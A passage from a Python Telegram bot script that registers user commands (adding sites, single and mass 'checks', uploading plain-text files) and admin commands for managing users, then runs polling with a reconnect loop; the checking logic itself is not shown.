    application = ApplicationBuilder().token(TOKEN).build()

    # User commands
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("stop", stop_check))
    application.add_handler(CommandHandler("add", add_site))
    application.add_handler(CommandHandler("vs", view_site))
    application.add_handler(CommandHandler("msh", mass_check))
    application.add_handler(CommandHandler("sh", single_check))
    application.add_handler(CommandHandler("fl", filer))
    application.add_handler(CommandHandler("filer", filer))
    application.add_handler(CommandHandler("info", user_info))
    application.add_handler(MessageHandler(filters.Document.ALL & filters.Document.MimeType("text/plain"), file_received))
    
    # Admin commands
    application.add_handler(CommandHandler("admin", admin_panel))
    application.add_handler(CommandHandler("adduser", add_user))
    application.add_handler(CommandHandler("deluser", del_user))
    application.add_handler(CommandHandler("users", list_users))
    application.add_handler(CommandHandler("stats", bot_stats))
    application.add_handler(CommandHandler("promote", promote_user))
    application.add_handler(CommandHandler("demote", demote_user))

    print("⟣ ʙᴏᴛ ɪs ʀᴜɴɴɪɴɢ")
    
    # Run with connection retry logic
    while True:
        try:
            application.run_polling()
        except Exception as e:
            print(f"Connection error: {e}")
            print("⟣ ʀᴇᴄᴏɴɴᴇᴄᴛɪɴɢ ɪɴ 10 sᴇᴄᴏɴᴅs...")
            time.sleep(10)